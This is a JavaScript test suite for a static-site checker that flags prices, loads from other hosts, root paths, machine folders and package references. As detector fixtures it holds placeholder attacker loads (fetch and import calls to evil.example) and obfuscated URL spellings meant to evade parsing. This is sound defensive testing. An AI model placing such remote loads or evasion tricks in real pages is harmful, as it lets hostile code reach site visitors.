// Delivery plants exercise each family law independently of its lawful lookalikes.

import {
	INERT_INLINE_NOTE,
	listScriptAttributes,
} from "../../../../shared/testing/fixtures/inline-script-values.mjs";

import { PART_DELIVERY } from "../../../../shared/config/part-delivery.mjs";

import { BUILT_EVIDENCE } from "../../../../check/built-evidence/settings.mjs";

import { describe, it } from "node:test";

import assert from "node:assert/strict";

import { posix } from "node:path";

import { parseHtml } from "../../../../../src/shared/build/html.mjs";

import {
	checkStaticLaws,
	checkDelivered,
} from "../../../../check/laws/check-laws.mjs";

import { calculateTextOrder } from "../../../../shared/repository/calculate-text-order.mjs";

const HOLDS_PRICE_PATTERN = /holds a price/;
const TRAILING_FROM_ANOTHER_HOST_PATTERN = /from another host$/;
const EXTERNAL_FETCH_FINDING_PATTERN =
	/^p\.html:3: loads fetch\("https:\/\/evil\.example\/t from another host$/;
const EXTERNAL_BASE_FINDING_PATTERN =
	/<base> href loads https:\/\/cdn\.example\/ from another host/;
const EXTERNAL_STYLESHEET_FINDING_PATTERN =
	/^a\.css:2: loads https:\/\/cdn\.test\/f\.css from another host$/;
const EXTERNAL_IMAGE_FINDING_PATTERN =
	/<image> href loads https:\/\/cdn\.test\/i\.png from another host/;
const DELIVERED_PACKAGE_IMPORT_PATTERN =
	/^cloudforest: built\.js:2: bare package specifier .+; keep packages out of delivered files$/;

const run = (body, head = "", assets = []) =>
	checkStaticLaws(
		{
			pages: [
				{
					path: "p.html",
					tree: parseHtml(
						`<html><head>${head}</head><body>${body}</body></html>`,
					),
				},
			],
			assets,
		},
		BUILT_EVIDENCE.laws,
	);

const readFindings = (...args) => run(...args).findings;

it("refuses an import map address on another host and accepts a local module", () => {
	const markup = (address) =>
		`<script type="importmap">{"imports":{"example":"${address}"}}</script>`;
	assert.deepEqual(readFindings("", markup("./module.js")), []);
	assert.deepEqual(readFindings("", markup("https://example.test/module.js")), [
		'p.html:1: an import map loads "https://example.test/module.js from another host',
	]);
});

describe("laws judge: price", () => {
	it("finds a price written with a symbol, a code or a word", () => {
		for (const text of [
			"From $5 a month",
			"3,50 €",
			"USD 12.40",
			"12 USD",
			"about 12 dollars",
			"£0.50",
		]) {
			const findings = readFindings(`<p data-label="a.b">${text}</p>`);
			assert.equal(findings.length, 1, text);
			assert.match(findings[0], HOLDS_PRICE_PATTERN);
		}
	});

	it("passes the lookalikes of a price", () => {
		for (const text of [
			"Dollar",
			"USD",
			"Cost",
			"5 GB",
			"$",
			"Up to 5 services",
		])
			assert.deepEqual(
				readFindings(`<p data-label="a.b">${text}</p>`),
				[],
				text,
			);
	});

	it("does not read a text of the data, a script or a template for a price", () => {
		assert.deepEqual(
			readFindings(
				'<p data-field="a/b.json#c">Costs $5</p><script>var a = "$5";</script><template>$5</template>',
			),
			[],
		);
	});

	it("reads an unmarked text, and a text of a supplement, as the site’s words", () => {
		assert.equal(readFindings("<p>$5</p>").length, 1);
		assert.equal(readFindings('<p data-supplement="s">$5</p>').length, 1);
	});
});

describe("laws judge: price, beyond one text node", () => {
	it("finds a price whose parts lie in different inline elements of one block", () => {
		for (const body of [
			'<p data-label="a.b"><span>$</span>5 a month</p>',
			'<p data-label="a.b"><b>5</b><b>0</b> cents</p>',
			"<p>From <i>$</i><i>5</i></p>",
		]) {
			const findings = readFindings(body);
			assert.equal(findings.length, 1, body);
			assert.match(findings[0], HOLDS_PRICE_PATTERN);
		}
	});

	it("does not join the texts of two blocks", () => {
		assert.deepEqual(
			readFindings(
				'<p data-label="a.b">$</p><p data-label="a.b">5 a month</p>',
			),
			[],
		);
		assert.deepEqual(readFindings("<ul><li>$</li><li>5</li></ul>"), []);
	});

	it("finds a price in the attributes a visitor hears or sees as text", () => {
		for (const attribute of ["aria-label", "title", "alt", "placeholder"]) {
			const findings = readFindings(
				`<img ${attribute}="Only $5 a month" src="a.svg">`,
			);
			assert.equal(findings.length, 1, attribute);
			assert.match(
				findings[0],
				new RegExp(`${attribute}="Only \\$5 a month" holds a price`),
			);
		}
	});

	it("finds the other written forms of a price", () => {
		for (const text of [
			"50 cents",
			"$.50",
			"5 US dollars",
			"¢50",
			"€,50",
			"12 euros",
			"£5",
		]) {
			assert.equal(readFindings(`<p>${text}</p>`).length, 1, text);
		}
	});

	it("holds the text of a hidden subtree like any other", () => {
		assert.equal(
			readFindings('<div hidden><p data-label="a.b">From $5</p></div>').length,
			1,
		);
	});

	it("passes the lookalikes of the other forms", () => {
		for (const text of [
			"percent",
			"5 percent",
			"Cents",
			"a dollar",
			"4.5 stars",
			"USD only",
		])
			assert.deepEqual(readFindings(`<p>${text}</p>`), [], text);
	});
});

it("leaves alone an element with the attribute data-choice, which a page of its own may use for other things", () => {
	assert.deepEqual(
		readFindings(
			'<button data-choice="recycle-bin" data-label="a.b">x</button>',
		),
		[],
	);
});

// biome-ignore lint/complexity/noExcessiveLinesPerFunction: The suite callback registers named cases; each case keeps the function length limit.
describe("laws judge: another host", () => {
	it("finds an address of another host in each place a page, a style or a script can load one", () => {
		const cases = [
			['<img src="https://cdn.test/a.png" alt="">', ""],
			['<img src="//cdn.test/a.png" alt="">', ""],
			['<img srcset="../a.png 1x, https://cdn.test/b.png 2x" alt="">', ""],
			['<video poster="https://cdn.test/p.png"></video>', ""],
			['<iframe src="https://cdn.test/f"></iframe>', ""],
			['<svg><use href="https://cdn.test/s.svg#a"></use></svg>', ""],
			['<div style="background: url(https://cdn.test/b.png)"></div>', ""],
			["", '<link rel="stylesheet" href="https://cdn.test/a.css">'],
			["", '<link rel="preconnect" href="https://cdn.test">'],
			["", '<script src="https://cdn.test/a.js"></script>'],
			["", '<style>.a { background: url("https://cdn.test/b.png") }</style>'],
			["", '<meta http-equiv="refresh" content="0; url=https://other.test/">'],
		];

		for (const [body, head] of cases) {
			const findings = readFindings(body, head);
			assert.equal(findings.length, 1, body + head);
			assert.match(findings[0], TRAILING_FROM_ANOTHER_HOST_PATTERN);
		}
	});

	it("reads the text of an inline script, with its line, and not the text of a script that is data", () => {
		const findings = readFindings(
			'<p>x</p>\n<script>\nfetch("https://evil.example/t");\n</script>',
		);

		assert.equal(findings.length, 1);
		assert.match(findings[0], EXTERNAL_FETCH_FINDING_PATTERN);
		assert.deepEqual(
			readFindings(
				'<script type="application/json">{"a":"fetch(\'https://evil.example/t\')"}</script>',
			),
			[],
		);
		assert.equal(
			readFindings(
				'<script type="module">import("https://evil.example/m.js")</script>',
			).length,
			1,
		);
	});

	it("reads the handler of an event attribute as a script", () => {
		assert.equal(
			readFindings(
				"<button onclick=\"fetch('https://evil.example/t')\">x</button>",
			).length,
			1,
		);
	});

	it("checks mixed-case executable types without trimming their whitespace", () => {
		const findings = readFindings(
			[
				'<script type="text/plain">fetch("https://example.test/data");</script>',
				'<script type="TeXt/EcMaScRiPt">fetch("https://example.test/mixed");</script>',
				'<script type="  text/javascript  ">fetch("https://example.test/padded");</script>',
			].join("\n"),
		);

		assert.deepEqual(findings, [
			'p.html:2: loads fetch("https://example.test/mixed from another host',
		]);
	});

	it("finds the base address of another host, which every relative load then follows", () => {
		assert.match(
			readFindings("", '<base href="https://cdn.example/">')[0],
			EXTERNAL_BASE_FINDING_PATTERN,
		);
		assert.deepEqual(readFindings("", '<base href="/app/">'), []);
	});

	it("finds an address in formaction, ping and the source set of a preload", () => {
		assert.equal(
			readFindings(
				'<form><button formaction="https://evil.example/f">x</button></form>',
			).length,
			1,
		);
		assert.equal(
			readFindings(
				'<a href="../x" ping="https://evil.example/p https://other.example/q">x</a>',
			).length,
			2,
		);
		assert.equal(
			readFindings(
				"",
				'<link rel="preload" as="image" imagesrcset="a.png 1x, https://evil.example/b.png 2x">',
			).length,
			1,
		);
	});

	it("finds an alternate style sheet as a load and an alternate of another kind as none", () => {
		assert.equal(
			readFindings(
				"",
				'<link rel="alternate stylesheet" href="https://cdn.example/a.css" title="t">',
			).length,
			1,
		);
		assert.deepEqual(
			readFindings(
				"",
				'<link rel="alternate" hreflang="de" href="https://cdn.example/de">',
			),
			[],
		);
	});

	it("finds an address that a browser reads as another host though it is written otherwise", () => {
		for (const address of [
			"/\\evil.example/x.png",
			"\\\\evil.example/x.png",
			"ht\ttps://evil.example/x.png",
			"https:\n//evil.example/x.png",
			" \thttps://evil.example/x.png",
		]) {
			assert.equal(
				readFindings(`<img src="${address}" alt="">`).length,
				1,
				JSON.stringify(address),
			);
		}
	});

	it("finds a static import of another host in a script file and in an inline script", () => {
		for (const text of [
			'import x from "https://evil.example/m.js";',
			"import { a, b } from '//evil.example/m.js';",
			'export * from "https://evil.example/m.js";',
			'import "https://evil.example/side.js";',
		]) {
			assert.equal(
				readFindings("", "", [{ path: "a.js", kind: "js", text }]).length,
				1,
				text,
			);
			assert.equal(
				readFindings(`<script type="module">${text}</script>`).length,
				1,
				text,
			);
		}
		assert.deepEqual(
			readFindings("", "", [
				{
					path: "a.js",
					kind: "js",
					text: 'import { a } from "./a.mjs"; const note = "from https://evil.example";',
				},
			]),
			[],
		);
	});

	it("reads the address of a refresh only in a meta that refreshes", () => {
		assert.deepEqual(
			readFindings(
				"",
				'<meta name="description" content="see url=https://other.test/ for more"><meta charset="utf-8">',
			),
			[],
		);
	});

	it("finds an address of another host in a stylesheet, a script and a drawing file, with its line", () => {
		const css = readFindings("", "", [
			{
				path: "a.css",
				kind: "css",
				text: '.a {}\n@import url("https://cdn.test/f.css");',
			},
		]);

		assert.match(css[0], EXTERNAL_STYLESHEET_FINDING_PATTERN);

		const scripts = [
			"fetch('https://api.test/x')",
			'new WebSocket("wss://live.test")',
			'import("https://cdn.test/m.js")',
			'image.src = "https://cdn.test/i.png"',
		];

		for (const text of scripts)
			assert.equal(
				readFindings("", "", [{ path: "a.js", kind: "js", text }]).length,
				1,
				text,
			);

		const drawing = readFindings("", "", [
			{
				path: "l.svg",
				kind: "svg",
				text: '<svg><image href="https://cdn.test/i.png"/></svg>',
			},
		]);

		assert.match(drawing[0], EXTERNAL_IMAGE_FINDING_PATTERN);
	});

	it("passes the links a reader follows, relative and data addresses, a canonical link and a script that only names an address", () => {
		const body =
			'<a href="https://aws.test/x">AWS</a><img src="../a.svg" alt=""><img src="data:image/gif;base64,R0lG" alt=""><svg><use href="#a"></use></svg>';
		const head =
			'<link rel="canonical" href="https://aws.test/c"><link rel="stylesheet" href="../a.css"><style>.a { background: url(../a.svg) }</style>';
		const assets = [
			{
				path: "a.css",
				kind: "css",
				text: '@font-face { src: url("../f.woff2") } .b { background: url(data:image/svg+xml,%3Csvg%3E) }',
			},
			{
				path: "a.js",
				kind: "js",
				text: "window.open('https://aws.test/x'); const link = 'https://aws.test/y'; fetch('../d.json');",
			},
		];

		assert.deepEqual(readFindings(body, head, assets), []);
	});
});

// biome-ignore lint/complexity/noExcessiveLinesPerFunction: The suite callback registers named cases; each case keeps the function length limit.
describe("laws judge: delivery", () => {
	const checkInput = (kind, text) =>
		checkDelivered(
			{
				site: "cloudforest",
				pages: [],
				assets: [{ path: `built.${kind}`, kind, text }],
			},
			PART_DELIVERY,
		).findings;

	it("checks delivered executable scripts without trimming their type", () => {
		const html = [
			'<script type="text/plain">import("/data");</script>',
			'<script type="\u00a0text/javascript\u00a0">import("/unicode");</script>',
			'<script type="TeXt/EcMaScRiPt">import("/mixed");</script>',
			'<script type=" \t\r\n\ftext/javascript\f\n\r\t ">import("/padded");</script>',
		].join("\n");

		assert.deepEqual(checkInput("html", html), [
			"cloudforest: built.html:3: root path /mixed; use a relative address",
		]);
	});

	it("finds a package folder in every delivered text kind and bare imports at their lines", () => {
		for (const kind of ["html", "svg", "css", "js", "mjs", "json", "txt"]) {
			assert.deepEqual(checkInput(kind, "\n../node_modules/example/file"), [
				`cloudforest: built.${kind}:2: names node_modules; keep packages out of delivered files`,
			]);
		}
		for (const text of [
			'import thing from "example";',
			'import("example");',
			'import "@scope/example";',
			'export * from "example/feature";',
			'import /* reason */ "example";',
			'import(/* reason */ "example");',
		]) {
			assert.match(
				checkInput("js", `\n${text}`)[0],
				DELIVERED_PACKAGE_IMPORT_PATTERN,
			);
		}
		assert.deepEqual(
			checkInput(
				"js",
				'import "./local.js"; import("../local.js"); import("https://example.test/tool.js"); import("//example.test/tool.js");',
			),
			[],
		);
		assert.deepEqual(
			checkInput(
				"js",
				'// import "example";\nconst explanation = \'import("example")\';',
			),
			[],
		);
	});

	it("finds machine folders in prose, scripts and other delivered text but not URI or relative path lookalikes", () => {
		const folders = [
			"Users/name/a",
			"home/name/a",
			"private/a",
			"tmp/a",
			"var/a",
			"opt/a",
		].map((folder) => `/${folder}`);

		for (const address of [
			...folders,
			["C:", "name", "a"].join("/"),
			["D:", "name", "a"].join("\\"),
			["~", "a"].join("/"),
			"file:///folder/a",
		]) {
			assert.deepEqual(
				checkInput("html", `<p>See this folder:\n${address}</p>`),
				[
					`cloudforest: built.html:2: machine path ${address}; keep machine folders out of delivered files`,
				],
			);
		}
		assert.deepEqual(
			checkInput(
				"json",
				'{"path":"../tmp/file","link":"https://example.test/home/name"}',
			),
			[],
		);
		assert.deepEqual(
			checkInput(
				"js",
				"// works from file:// as from a host; file:/// is the scheme and root alone",
			),
			[],
		);
	});

	it("finds root paths in markup, styles, scripts and a generated loader list at their lines", () => {
		const cases = [
			["html", '<a href="/a">Link</a>'],
			["html", '<img src="/a">'],
			["html", '<img srcset="local.svg 1x, /a 2x">'],
			["html", '<form action="/a"></form>'],
			["html", '<p style="background: url(/a)">x</p>'],
			["html", '<script type="module">import("/a");</script>'],
			[
				"html",
				'<script type="importmap">{"imports":{"example":"/a"}}</script>',
			],
			["svg", '<svg><image href="/a"/></svg>'],
			["css", '.a { background: url("/a") }'],
			["css", '@import "/a";'],
			["css", '@import url("/a");'],
			["js", 'import x from "/a"'],
			["mjs", 'import("/a")'],
			["js", 'fetch("/a")'],
			["js", 'fetch(/* resource */ "/a")'],
			["js", 'image.src = "/a"'],
			["js", 'node.setAttribute("href", "/a")'],
			["js", 'window.CTales.parts.declare([{"name":"one","file":"/a"}]);'],
		];

		for (const [kind, text] of cases) {
			assert.deepEqual(
				checkInput(kind, `\n${text}`),
				[`cloudforest: built.${kind}:2: root path /a; use a relative address`],
				text,
			);
		}
		assert.deepEqual(
			checkInput(
				"html",
				'<p>Use /a as a term, not a link</p><a href="//example.test/a">Read</a><img src="../a">',
			),
			[],
		);
		assert.deepEqual(
			checkInput(
				"css",
				'@import url("theme.css"); .a { background: url(//example.test/a) }',
			),
			[],
		);
		assert.deepEqual(
			checkInput(
				"js",
				'fetch("a.json"); const note = "/a"; window.CTales.parts.declare([{"file":"a.js"}]);',
			),
			[],
		);
		assert.deepEqual(
			checkInput("js", '// fetch("/a")\nconst note = \'fetch("/a")\';'),
			[],
		);
	});

	for (const attribute of ["src", "SRC", "HrEf", "ACTION"]) {
		it(`refuses a root address in a DOM write to ${attribute}`, () => {
			assert.deepEqual(
				checkInput(
					"js",
					`\nnode.setAttribute("${attribute}", "/Assets/Icon.svg");`,
				),
				[
					"cloudforest: built.js:2: root path /Assets/Icon.svg; use a relative address",
				],
			);
		});
	}

	it("allows relative DOM addresses and keeps JavaScript member names case-sensitive", () => {
		assert.deepEqual(
			checkInput(
				"js",
				[
					'node.setAttribute("SRC", "./Assets/Icon.svg");',
					'node.SetAttribute("src", "/Assets/Icon.svg");',
					'node.SRC = "/Assets/Icon.svg";',
					'node.setAttribute("data-src", "/Assets/Icon.svg");',
				].join("\n"),
			),
			[],
		);
	});

	it("finds every independent delivery plant at its own line", () => {
		const files = {
			"cloudforest/review.html":
				"<p>../node_modules/pkg.js</p>\n<p>/Volumes/work/log.txt</p>\n<a href='/catalog/one'>one</a>\n<img src='/picture.svg'>\n<img srcset='a.svg 1x, /picture2.svg 2x'>\n<form action='/submit-x'></form>\n<img\n src='/on-line-eight.svg'>\n",
			"cloudforest/review.css":
				"/* node_modules/example /Library/log/a */\n.x{background:url('/tile.jpg')}\n@import '/theme-x.css';\n@import /* theme */ '/alternate-theme.css';\n",
			"cloudforest/review.js":
				"// node_modules/example /mnt/work/a\nimport {a} from '/example-x.mjs';\nimport('/dynamic-x.mjs');\nfetch('/record-x.json');\nfetch(('/record-y.json'));\nwindow.CTales.parts.declare([{name:'x',file:'/part-x.js'}]);\nimport 'package-x';\n",
			"cloudforest/review.mjs":
				"// node_modules/example /srv/app/file\nimport '@example/tool';\n",
			"cloudballoon/review.svg":
				"<svg><desc>node_modules/example /root/work/log</desc>\n<image href='/picture-x.png'/></svg>",
			"cloudsunset/review.json":
				'{"package":"node_modules/example", "path":"/boot/work/log"}\n',
			"cloudsoup/review.webmanifest":
				'{"description":"node_modules/example /etc/project/run"}\n',
			"cloudforest/review.txt": [
				"node_modules/example",
				posix.join("/", "home", "work", "deferred"),
				posix.join("/", "home"),
				"",
			].join("\n"),
			"review-extensionless": "node_modules/example\n/opt/review/tool\n",
			"shared/review-deferred.mjs": "import bare from '@example/deferred';\n",
			"cloudforest/review.xml":
				"<entry>node_modules/example /usr/work/run</entry>\n",
		};
		const expectedFindings = [
			"cloudballoon: dist/cloudballoon/review.svg:1: machine path /root/work/log; keep machine folders out of delivered files",
			"cloudballoon: dist/cloudballoon/review.svg:1: names node_modules; keep packages out of delivered files",
			"cloudballoon: dist/cloudballoon/review.svg:2: root path /picture-x.png; use a relative address",
			"cloudforest: dist/cloudforest/review.css:1: machine path /Library/log/a; keep machine folders out of delivered files",
			"cloudforest: dist/cloudforest/review.css:1: names node_modules; keep packages out of delivered files",
			"cloudforest: dist/cloudforest/review.css:2: root path /tile.jpg; use a relative address",
			"cloudforest: dist/cloudforest/review.css:3: root path /theme-x.css; use a relative address",
			"cloudforest: dist/cloudforest/review.html:1: names node_modules; keep packages out of delivered files",
			"cloudforest: dist/cloudforest/review.html:2: machine path /Volumes/work/log.txt; keep machine folders out of delivered files",
			"cloudforest: dist/cloudforest/review.html:3: root path /catalog/one; use a relative address",
			"cloudforest: dist/cloudforest/review.html:4: root path /picture.svg; use a relative address",
			"cloudforest: dist/cloudforest/review.html:5: root path /picture2.svg; use a relative address",
			"cloudforest: dist/cloudforest/review.html:6: root path /submit-x; use a relative address",
			"cloudforest: dist/cloudforest/review.html:8: root path /on-line-eight.svg; use a relative address",
			"cloudforest: dist/cloudforest/review.js:1: machine path /mnt/work/a; keep machine folders out of delivered files",
			"cloudforest: dist/cloudforest/review.js:1: names node_modules; keep packages out of delivered files",
			"cloudforest: dist/cloudforest/review.js:2: root path /example-x.mjs; use a relative address",
			"cloudforest: dist/cloudforest/review.js:3: root path /dynamic-x.mjs; use a relative address",
			"cloudforest: dist/cloudforest/review.js:4: root path /record-x.json; use a relative address",
			"cloudforest: dist/cloudforest/review.js:6: root path /part-x.js; use a relative address",
			"cloudforest: dist/cloudforest/review.js:7: bare package specifier package-x; keep packages out of delivered files",
			"cloudforest: dist/cloudforest/review.mjs:1: machine path /srv/app/file; keep machine folders out of delivered files",
			"cloudforest: dist/cloudforest/review.mjs:1: names node_modules; keep packages out of delivered files",
			"cloudforest: dist/cloudforest/review.mjs:2: bare package specifier @example/tool; keep packages out of delivered files",
			"cloudforest: dist/cloudforest/review.txt:1: names node_modules; keep packages out of delivered files",
			"cloudforest: dist/cloudforest/review.txt:2: machine path " +
				posix.join("/", "home", "work", "deferred") +
				"; keep machine folders out of delivered files",
			"cloudforest: dist/cloudforest/review.xml:1: machine path /usr/work/run; keep machine folders out of delivered files",
			"cloudforest: dist/cloudforest/review.xml:1: names node_modules; keep packages out of delivered files",
			"cloudsoup: dist/cloudsoup/review.webmanifest:1: machine path /etc/project/run; keep machine folders out of delivered files",
			"cloudsoup: dist/cloudsoup/review.webmanifest:1: names node_modules; keep packages out of delivered files",
			"cloudsunset: dist/cloudsunset/review.json:1: machine path /boot/work/log; keep machine folders out of delivered files",
			"cloudsunset: dist/cloudsunset/review.json:1: names node_modules; keep packages out of delivered files",
			"family: dist/review-extensionless:1: names node_modules; keep packages out of delivered files",
			"family: dist/review-extensionless:2: machine path /opt/review/tool; keep machine folders out of delivered files",
			"shared: dist/shared/review-deferred.mjs:1: bare package specifier @example/deferred; keep packages out of delivered files",
			"cloudforest: dist/cloudforest/review.css:4: root path /alternate-theme.css; use a relative address",
			"cloudforest: dist/cloudforest/review.js:5: root path /record-y.json; use a relative address",
			"cloudforest: dist/cloudforest/review.txt:3: machine path " +
				"/" +
				"home; keep machine folders out of delivered files",
		];
		const findings = Object.entries(files).flatMap(([path, text]) => {
			const product = path.includes("/") ? path.split("/")[0] : "family";

			return checkDelivered(
				{
					site: product,
					pages: [],
					assets: [
						{ path: `dist/${path}`, kind: path.split(".").at(-1), text },
					],
				},
				PART_DELIVERY,
			).findings;
		});

		assert.deepEqual(
			findings.sort(calculateTextOrder),
			expectedFindings.sort(calculateTextOrder),
		);
	});

	it("passes every independent lawful delivery twin", () => {
		const files = {
			"cloudforest/review.html":
				"<a href='//example.test/home/x'>read</a>\n<a href='https://example.test/opt/x'>read</a>\n<img src='../var/a.svg'><a href='#fragment'>read</a>\n<img src='data:image/gif;base64,R0lG'>\n",
			"cloudforest/review.css":
				".x{background:url(../tmp/image.svg)}\n/* example: url(/relative-to-host.svg) */\n.x::after{content:'url(/sample)' }\n",
			"cloudforest/review.js":
				"// works from file:// as from a host\nconst pattern = /" +
				"home/;\nconst result = a /" +
				"tmp/b;\nconst normal = a/b;\nconst slash = /foo/;\nimport('./x.js');\nimport('https://example.test/pkg');\n",
			"cloudforest/review.json":
				'{"word":"/not-an-address","relative":"../Users/a","url":"https://example.test/home/a"}\n',
		};

		for (const [path, text] of Object.entries(files))
			assert.deepEqual(checkInput(path.split(".").at(-1), text), [], path);
	});

	it("distinguishes whole machine folder names from script expressions and folder prefixes", () => {
		for (const folder of ["home", "tmp", "Users", "var"]) {
			for (const tail of ["", "/"]) {
				const path = `/${folder}${tail}`;
				for (const [kind, text] of [
					["txt", path],
					["js", JSON.stringify(path)],
					["html", `<p>${path}</p>`],
				]) {
					assert.deepEqual(checkInput(kind, `\n${text}`), [
						"cloudforest: built." +
							kind +
							":2: machine path " +
							path +
							"; keep machine folders out of delivered files",
					]);
				}
			}
		}
		assert.deepEqual(
			checkInput("txt", "/homeward /tmp-cache /various /home.css"),
			[],
		);
		assert.deepEqual(
			checkInput(
				"html",
				"<var>x</var><script>const pattern = /" +
					"home/; const result = a /" +
					"tmp/b;</script>",
			),
			[],
		);
		assert.deepEqual(
			checkInput(
				"html",
				'<button onclick="const re = /' +
					"home/; return a /" +
					'tmp/b;">Go</button>',
			),
			[],
		);
		assert.deepEqual(
			checkInput("js", ["// /", 'home\nconst p = "/', 'tmp";'].join("")),
			[
				"cloudforest: built.js:1: machine path " +
					"/" +
					"home; keep machine folders out of delivered files",
				"cloudforest: built.js:2: machine path " +
					"/" +
					"tmp; keep machine folders out of delivered files",
			],
		);
	});

	it("judges CSS addresses in import and url positions in files and markup", () => {
		assert.deepEqual(
			checkInput(
				"css",
				'@import /* theme */ "/a";\n.x { background: url(/* asset */ "/b") }',
			),
			[
				"cloudforest: built.css:1: root path /a; use a relative address",
				"cloudforest: built.css:2: root path /b; use a relative address",
			],
		);
		assert.deepEqual(
			checkInput(
				"html",
				`<style>/* url(/a) */ .x { content: "url(/b)" }</style><div style="content: 'url(/c)'"></div>`,
			),
			[],
		);
		assert.deepEqual(
			checkInput("html", '<div\n style="background: url(/a)"></div>'),
			["cloudforest: built.html:2: root path /a; use a relative address"],
		);
	});

	it("unwraps nested literal call arguments without unwrapping computed expressions", () => {
		for (const text of [
			'fetch(("/a"))',
			'import((("/a")))',
			'new Worker(( "/a" ))',
			'importScripts(("/a"))',
		]) {
			assert.deepEqual(checkInput("js", text), [
				"cloudforest: built.js:1: root path /a; use a relative address",
			]);
		}
		assert.deepEqual(checkInput("js", 'import(("package-x"))'), [
			"cloudforest: built.js:1: bare package specifier package-x; keep packages out of delivered files",
		]);
		assert.deepEqual(
			checkInput(
				"js",
				'fetch(("./a")); import(("https://example.test/x")); fetch(("/a" + suffix));',
			),
			[],
		);
	});

	it("judges decoded js values without losing the spelling line", () => {
		const encoded =
			"const folder = '\\u002fhome/reader';\nconst second = '\\x2fhome/reader';\nconst template = `\\u{2f}home/reader`;\nfetch('\\/photo.svg');\nfetch('\\\n/photo.svg');\nimport('\\u0065xample');\nconst packageName = '\\x6eode_modules/example';";
		const expectedFindings = [
			[
				1,
				"machine path " +
					"/" +
					"home/reader; keep machine folders out of delivered files",
			],
			[
				2,
				"machine path " +
					"/" +
					"home/reader; keep machine folders out of delivered files",
			],
			[
				3,
				"machine path " +
					"/" +
					"home/reader; keep machine folders out of delivered files",
			],
			[4, "root path /photo.svg; use a relative address"],
			[6, "root path /photo.svg; use a relative address"],
			[
				7,
				"bare package specifier example; keep packages out of delivered files",
			],
			[8, "names node_modules; keep packages out of delivered files"],
		].map(([line, finding]) => `cloudforest: built.js:${line}: ${finding}`);

		assert.deepEqual(
			checkInput("js", encoded).sort(calculateTextOrder),
			expectedFindings.sort(calculateTextOrder),
		);
		assert.deepEqual(
			checkInput(
				"js",
				"fetch('\\x2e\\x2fphoto.svg');\nimport('\\x2f\\x2fexample.test/asset.js');\nconst relative = '\\x2e\\x2e\\x2fhome/reader';",
			),
			[],
		);
	});

	it("judges decoded html values without losing the spelling line", () => {
		const encoded =
			"<p>&#47;home/reader</p>\n<p>&#x2f;home/reader</p>\n<p>&sol;home/reader</p>\n<img src='&sol;photo.svg'>\n<p>node&lowbar;modules/example</p>\n<p>&#10; &sol;home/reader</p>";
		const expectedFindings = [
			[
				1,
				"machine path " +
					"/" +
					"home/reader; keep machine folders out of delivered files",
			],
			[
				2,
				"machine path " +
					"/" +
					"home/reader; keep machine folders out of delivered files",
			],
			[
				3,
				"machine path " +
					"/" +
					"home/reader; keep machine folders out of delivered files",
			],
			[4, "root path /photo.svg; use a relative address"],
			[5, "names node_modules; keep packages out of delivered files"],
			[
				6,
				"machine path " +
					"/" +
					"home/reader; keep machine folders out of delivered files",
			],
		].map(([line, finding]) => `cloudforest: built.html:${line}: ${finding}`);

		assert.deepEqual(
			checkInput("html", encoded).sort(calculateTextOrder),
			expectedFindings.sort(calculateTextOrder),
		);
		assert.deepEqual(
			checkInput(
				"html",
				"<a href='&period;&period;&sol;home/reader'>read</a>\n<a href='&sol;&sol;example.test/home/reader'>read</a>",
			),
			[],
		);
	});

	it("judges decoded css values without losing the spelling line", () => {
		const encoded =
			"@media print { .x { background: u\\72l('/photo.svg'); } }\n@im\\70ort '\\2f theme.css';\n.x { background: url(\\2f photo.svg); }\n.x::after { content: '\\2f home/reader'; }\n.x::after { content: 'node\\5f modules'; }";
		const expectedFindings = [
			[1, "root path /photo.svg; use a relative address"],
			[2, "root path /theme.css; use a relative address"],
			[3, "root path /photo.svg; use a relative address"],
			[
				4,
				"machine path " +
					"/" +
					"home/reader; keep machine folders out of delivered files",
			],
			[5, "names node_modules; keep packages out of delivered files"],
		].map(([line, finding]) => `cloudforest: built.css:${line}: ${finding}`);

		assert.deepEqual(
			checkInput("css", encoded).sort(calculateTextOrder),
			expectedFindings.sort(calculateTextOrder),
		);
		assert.deepEqual(
			checkInput(
				"css",
				"@im\\70ort '\\2e /theme.css';\n.x { background: u\\72l('\\2f \\2f example.test/photo.svg'); }\n.x { background: url(\\2e \\2e \\2f home/reader); }",
			),
			[],
		);
	});

	it("uses the same decoding for structured addresses and nested markup code", () => {
		assert.deepEqual(
			checkInput(
				"html",
				'<script type="importmap">{"imports":{"tool":"\\u002fmodule.js"}}</script>',
			),
			[
				"cloudforest: built.html:1: root path /module.js; use a relative address",
			],
		);
		assert.deepEqual(
			checkInput(
				"html",
				'<button onclick="fetch(&#39;\\x2fphoto.svg&#39;)">Go</button>',
			),
			[
				"cloudforest: built.html:1: root path /photo.svg; use a relative address",
			],
		);
		assert.deepEqual(
			checkInput(
				"html",
				'<div style="background: u\\72l(&quot;\\2f photo.svg&quot;)">Go</div>',
			),
			[
				"cloudforest: built.html:1: root path /photo.svg; use a relative address",
			],
		);
	});

	it("reports the attribute line for each multiline markup address", () => {
		assert.deepEqual(
			checkInput(
				"html",
				'<img\n src="/a"\n srcset="a.svg 1x, /b 2x">\n<a\n href="/c">Read</a>',
			),
			[
				"cloudforest: built.html:2: root path /a; use a relative address",
				"cloudforest: built.html:3: root path /b; use a relative address",
				"cloudforest: built.html:5: root path /c; use a relative address",
			],
		);
	});
});

const lawReaders = [
	{
		name: "source laws",
		script: 'fetch("https://example.test/fonts");',
		read: (html) =>
			checkStaticLaws(
				{
					pages: [{ path: "p.html", tree: parseHtml(html) }],
					context: {},
				},
				BUILT_EVIDENCE.laws,
			),
		finding:
			'p.html:2: loads fetch("https://example.test/fonts from another host',
		unit: "scanned files",
	},
	{
		name: "delivery laws",
		script: 'import("/fonts");',
		read: (html) =>
			checkDelivered(
				{
					site: "cloudforest",
					pages: [],
					assets: [{ path: "p.html", kind: "html", text: html }],
				},
				PART_DELIVERY,
			),
		finding: "cloudforest: p.html:2: root path /fonts; use a relative address",
		unit: "delivery files",
	},
];
for (const reader of lawReaders) {
	it(`${reader.name} preserves the finding beside an inert inline note`, () => {
		for (const firstLine of ["", INERT_INLINE_NOTE]) {
			const result = reader.read(
				firstLine +
					'\n<script type="text/javascript">' +
					reader.script +
					"</script>",
			);
			assert.deepEqual(result.findings, [reader.finding]);
			assert.equal(result.counts[reader.unit], 1);
		}
	});
}

for (const reader of lawReaders) {
	it(`${reader.name} applies its script type and src policy`, () => {
		for (const { attributes, lawReads } of listScriptAttributes()) {
			const result = reader.read(
				`\n<script${attributes}>${reader.script}</script>`,
			);
			assert.deepEqual(
				result.findings,
				lawReads ? [reader.finding] : [],
				attributes,
			);
			assert.equal(result.counts[reader.unit], 1);
		}
	});
}

